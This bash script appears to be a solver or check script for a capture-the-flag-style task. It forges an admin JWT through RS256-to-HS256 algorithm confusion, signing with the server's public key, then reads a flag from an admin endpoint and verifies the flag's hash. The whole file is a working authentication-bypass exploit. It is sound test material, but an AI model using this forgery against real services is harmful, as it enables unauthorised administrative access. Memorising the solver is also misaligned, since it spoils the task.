#!/usr/bin/env bash
set -euo pipefail

BASE_URL="http://${TARGET_HOST}:${TARGET_PORT}"

# Step 1: log in and fetch the server's RSA public key
curl -sS -X POST "${BASE_URL}/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"guest","password":"guest123"}' >/dev/null
curl -sS "${BASE_URL}/public.pem" -o partner-public.pem

# Step 2: forge an HS256 admin token using the public key as the HMAC secret
ADMIN_TOKEN=$(python3 - partner-public.pem <<'PY'
import base64, hashlib, hmac, json, sys

key = open(sys.argv[1], "rb").read()

def b64(obj):
    return base64.urlsafe_b64encode(json.dumps(obj, separators=(",", ":")).encode()).rstrip(b"=").decode()

header = {"alg": "HS256", "typ": "JWT"}
payload = {"sub": 1, "username": "admin", "role": "admin"}
signing_input = b64(header) + "." + b64(payload)
sig = base64.urlsafe_b64encode(hmac.new(key, signing_input.encode(), hashlib.sha256).digest()).rstrip(b"=").decode()
print(signing_input + "." + sig)
PY
)

# Step 3: call the admin endpoint with the forged token
FLAG=$(curl -sS -H "Authorization: Bearer ${ADMIN_TOKEN}" "${BASE_URL}/api/admin/flag" \
  | python3 -c "import json,sys; print(json.load(sys.stdin)['flag'].strip())")

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
